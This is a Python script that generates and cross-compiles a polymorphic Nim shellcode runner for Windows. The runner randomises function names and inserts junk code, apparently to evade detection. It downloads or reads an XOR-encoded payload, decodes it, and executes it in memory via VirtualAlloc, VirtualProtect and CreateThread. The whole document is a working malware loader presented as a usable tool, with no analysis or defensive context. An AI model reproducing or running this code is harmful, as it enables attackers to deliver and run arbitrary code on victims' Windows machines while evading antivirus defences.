#!/usr/bin/env python3
"""Generate and cross-compile a polymorphic Nim shellcode runner."""

import argparse
import os
import random
import string
import subprocess


def rand_name(min_len=6, max_len=12):
    first = random.choice(string.ascii_lowercase)
    rest = ''.join(random.choices(string.ascii_lowercase + string.digits,
                                  k=random.randint(min_len, max_len)))
    return first + rest


def generate(output_path="runner.nim"):
    names = {
        token: rand_name() for token in (
            "DECODE", "SHA", "HEX", "VERIFY", "EXECUTE", "DOWNLOAD", "MAIN", "JUNK",
        )
    }
    junk_left = random.randint(17, 97)
    junk_right = random.randint(11, 89)
    junk_rounds = random.randint(3, 11)

    template = r'''import std/[base64, httpclient, os, parseopt, strutils]

when defined(windows):
  proc VirtualAlloc(address: pointer, size: csize_t, kind: uint32, protect: uint32): pointer {.
    importc: "VirtualAlloc", stdcall, dynlib: "kernel32".}
  proc VirtualProtect(address: pointer, size: csize_t, protect: uint32, old: ptr uint32): int32 {.
    importc: "VirtualProtect", stdcall, dynlib: "kernel32".}
  proc RtlMoveMemory(destination: pointer, source: pointer, length: csize_t) {.
    importc: "RtlMoveMemory", stdcall, dynlib: "ntdll".}
  proc CreateThread(attributes: pointer, stackSize: csize_t, start: pointer,
                    parameter: pointer, flags: uint32, threadId: pointer): pointer {.
    importc: "CreateThread", stdcall, dynlib: "kernel32".}
  proc WaitForSingleObject(handle: pointer, milliseconds: uint32): uint32 {.
    importc: "WaitForSingleObject", stdcall, dynlib: "kernel32".}

proc __JUNK__(): int =
  var value = __JUNK_LEFT__
  for index in 0 ..< __JUNK_ROUNDS__:
    value = (value * 3) xor (index + __JUNK_RIGHT__)
  return value

proc __SHA__(data: string): array[32, byte] =
  const constants = [
    0x428a2f98'u32, 0x71374491'u32, 0xb5c0fbcf'u32, 0xe9b5dba5'u32,
    0x3956c25b'u32, 0x59f111f1'u32, 0x923f82a4'u32, 0xab1c5ed5'u32,
    0xd807aa98'u32, 0x12835b01'u32, 0x243185be'u32, 0x550c7dc3'u32,
    0x72be5d74'u32, 0x80deb1fe'u32, 0x9bdc06a7'u32, 0xc19bf174'u32,
    0xe49b69c1'u32, 0xefbe4786'u32, 0x0fc19dc6'u32, 0x240ca1cc'u32,
    0x2de92c6f'u32, 0x4a7484aa'u32, 0x5cb0a9dc'u32, 0x76f988da'u32,
    0x983e5152'u32, 0xa831c66d'u32, 0xb00327c8'u32, 0xbf597fc7'u32,
    0xc6e00bf3'u32, 0xd5a79147'u32, 0x06ca6351'u32, 0x14292967'u32,
    0x27b70a85'u32, 0x2e1b2138'u32, 0x4d2c6dfc'u32, 0x53380d13'u32,
    0x650a7354'u32, 0x766a0abb'u32, 0x81c2c92e'u32, 0x92722c85'u32,
    0xa2bfe8a1'u32, 0xa81a664b'u32, 0xc24b8b70'u32, 0xc76c51a3'u32,
    0xd192e819'u32, 0xd6990624'u32, 0xf40e3585'u32, 0x106aa070'u32,
    0x19a4c116'u32, 0x1e376c08'u32, 0x2748774c'u32, 0x34b0bcb5'u32,
    0x391c0cb3'u32, 0x4ed8aa4a'u32, 0x5b9cca4f'u32, 0x682e6ff3'u32,
    0x748f82ee'u32, 0x78a5636f'u32, 0x84c87814'u32, 0x8cc70208'u32,
    0x90befffa'u32, 0xa4506ceb'u32, 0xbef9a3f7'u32, 0xc67178f2'u32,
  ]
  var message: seq[byte]
  for character in data:
    message.add byte(character)
  let bitLength = uint64(message.len) * 8'u64
  message.add 0x80'u8
  while message.len mod 64 != 56:
    message.add 0'u8
  for shift in [56, 48, 40, 32, 24, 16, 8, 0]:
    message.add byte((bitLength shr shift) and 0xff)

  var state = [
    0x6a09e667'u32, 0xbb67ae85'u32, 0x3c6ef372'u32, 0xa54ff53a'u32,
    0x510e527f'u32, 0x9b05688c'u32, 0x1f83d9ab'u32, 0x5be0cd19'u32,
  ]
  for chunk in 0 ..< message.len div 64:
    var words: array[64, uint32]
    let offset = chunk * 64
    for index in 0 ..< 16:
      let position = offset + index * 4
      words[index] = (uint32(message[position]) shl 24) or
        (uint32(message[position + 1]) shl 16) or
        (uint32(message[position + 2]) shl 8) or uint32(message[position + 3])
    for index in 16 ..< 64:
      let x = words[index - 15]
      let y = words[index - 2]
      let s0 = ((x shr 7) or (x shl 25)) xor ((x shr 18) or (x shl 14)) xor (x shr 3)
      let s1 = ((y shr 17) or (y shl 15)) xor ((y shr 19) or (y shl 13)) xor (y shr 10)
      words[index] = words[index - 16] + s0 + words[index - 7] + s1

    var a = state[0]
    var b = state[1]
    var c = state[2]
    var d = state[3]
    var e = state[4]
    var f = state[5]
    var g = state[6]
    var h = state[7]
    for index in 0 ..< 64:
      let s1 = ((e shr 6) or (e shl 26)) xor ((e shr 11) or (e shl 21)) xor
        ((e shr 25) or (e shl 7))
      let choose = (e and f) xor ((not e) and g)
      let first = h + s1 + choose + constants[index] + words[index]
      let s0 = ((a shr 2) or (a shl 30)) xor ((a shr 13) or (a shl 19)) xor
        ((a shr 22) or (a shl 10))
      let majority = (a and b) xor (a and c) xor (b and c)
      let second = s0 + majority
      h = g
      g = f
      f = e
      e = d + first
      d = c
      c = b
      b = a
      a = first + second
    state[0] = state[0] + a
    state[1] = state[1] + b
    state[2] = state[2] + c
    state[3] = state[3] + d
    state[4] = state[4] + e
    state[5] = state[5] + f
    state[6] = state[6] + g
    state[7] = state[7] + h

  for index in 0 ..< 8:
    for shift in [24, 16, 8, 0]:
      let position = index * 4 + (3 - shift div 8)
      result[position] = byte((state[index] shr shift) and 0xff)

proc __HEX__(digest: array[32, byte]): string =
  const alphabet = "0123456789abcdef"
  for value in digest:
    result.add alphabet[int(value shr 4)]
    result.add alphabet[int(value and 0x0f)]

proc __VERIFY__(encoded: string, expected: string) =
  if expected.len == 0:
    return
  if expected.len != 64 or __HEX__(__SHA__(encoded)) != expected.toLowerAscii():
    raise newException(ValueError, "payload SHA-256 mismatch")

proc __DECODE__(encoded: string): string =
  let blob = base64.decode(encoded)
  if blob.len < 2:
    raise newException(ValueError, "payload invalid")
  let key = blob[0].byte
  result = newString(blob.len - 1)
  for index in 0 ..< result.len:
    result[index] = char(blob[index + 1].byte xor key)

proc __DOWNLOAD__(url: string): string =
  var client = newHttpClient(timeout = 30000)
  result = client.getContent(url)
  if result.len > 64 * 1024 * 1024:
    raise newException(ValueError, "payload exceeds 64 MiB")

when defined(windows):
  proc __EXECUTE__(payload: var string) =
    if payload.len == 0:
      raise newException(ValueError, "empty payload")
    let memory = VirtualAlloc(nil, csize_t(payload.len), 0x3000, 0x04)
    if memory == nil:
      raise newException(OSError, "VirtualAlloc failed")
    RtlMoveMemory(memory, unsafeAddr payload[0], csize_t(payload.len))
    var oldProtect: uint32
    if VirtualProtect(memory, csize_t(payload.len), 0x20, addr oldProtect) == 0:
      raise newException(OSError, "VirtualProtect failed")
    let thread = CreateThread(nil, csize_t(33554432), memory, nil, 0x00010000, nil)
    if thread == nil:
      raise newException(OSError, "CreateThread failed")
    discard WaitForSingleObject(thread, 0xffffffff'u32)

proc __MAIN__() =
  var localPath = ""
  var remoteUrl = ""
  var expectedHash = ""
  var parser = initOptParser(commandLineParams())
  for kind, key, value in parser.getopt():
    case kind
    of cmdLongOption, cmdShortOption:
      case key
      of "local": localPath = value
      of "remote": remoteUrl = value
      of "sha256": expectedHash = value
      else: raise newException(ValueError, "unknown option: " & key)
    of cmdArgument:
      raise newException(ValueError, "unexpected argument: " & key)
    of cmdEnd:
      discard
  if localPath.len == 0 and remoteUrl.len == 0:
    raise newException(ValueError, "usage: runner_nim.exe -local FILE | -remote URL -sha256 HASH")
  if localPath.len != 0 and remoteUrl.len != 0:
    raise newException(ValueError, "use either -local or -remote, not both")
  if remoteUrl.len != 0 and expectedHash.len == 0:
    raise newException(ValueError, "-sha256 is required for remote payloads")
  let encoded = if localPath.len != 0: readFile(localPath) else: __DOWNLOAD__(remoteUrl)
  __VERIFY__(encoded, expectedHash)
  var payload = __DECODE__(encoded)
  discard __JUNK__()
  when defined(windows):
    __EXECUTE__(payload)
  else:
    echo "decoded=", payload.len, " sha256=", __HEX__(__SHA__(payload))

when isMainModule:
  when defined(windows):
    __MAIN__()
  else:
    let encoded = "A2JhYA=="
    __VERIFY__("abc", "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad")
    doAssert __DECODE__(encoded) == "abc"
    doAssert __HEX__(__SHA__(__DECODE__(encoded))) ==
      "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad"
    echo "nim-runner-self-test-ok"
'''

    replacements = {f"__{token}__": value for token, value in names.items()}
    replacements.update({
        "__JUNK_LEFT__": str(junk_left),
        "__JUNK_RIGHT__": str(junk_right),
        "__JUNK_ROUNDS__": str(junk_rounds),
    })
    for token, value in replacements.items():
        template = template.replace(token, value)
    with open(output_path, "w", encoding="utf-8") as stream:
        stream.write(template)
    print(f"[+] Generated Nim runner: {output_path}")
    return output_path


def compile(source_path, output_path="runner_nim.exe"):
    output_path = os.path.abspath(output_path)
    command = [
        "nim", "c", "--os:windows", "--cpu:amd64", "-d:mingw", "-d:release",
        "--gcc.exe:x86_64-w64-mingw32-gcc",
        "--gcc.linkerexe:x86_64-w64-mingw32-gcc",
        "--mm:orc", "--opt:speed", "--passL:-s", "--hints:off", "--warnings:off",
        "-o:" + output_path, source_path,
    ]
    result = subprocess.run(command, capture_output=True, text=True)
    if result.returncode:
        print(result.stderr or result.stdout)
        return False
    print(f"[+] Compiled Nim runner: {output_path} ({os.path.getsize(output_path)} bytes)")
    return True


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Polymorphic Nim runner generator")
    parser.add_argument("-o", "--output", default="runner_nim.exe")
    parser.add_argument("--source", default="runner.nim")
    parser.add_argument("--source-only", action="store_true")
    args = parser.parse_args()
    generate(args.source)
    if not args.source_only and not compile(args.source, args.output):
        raise SystemExit(1)
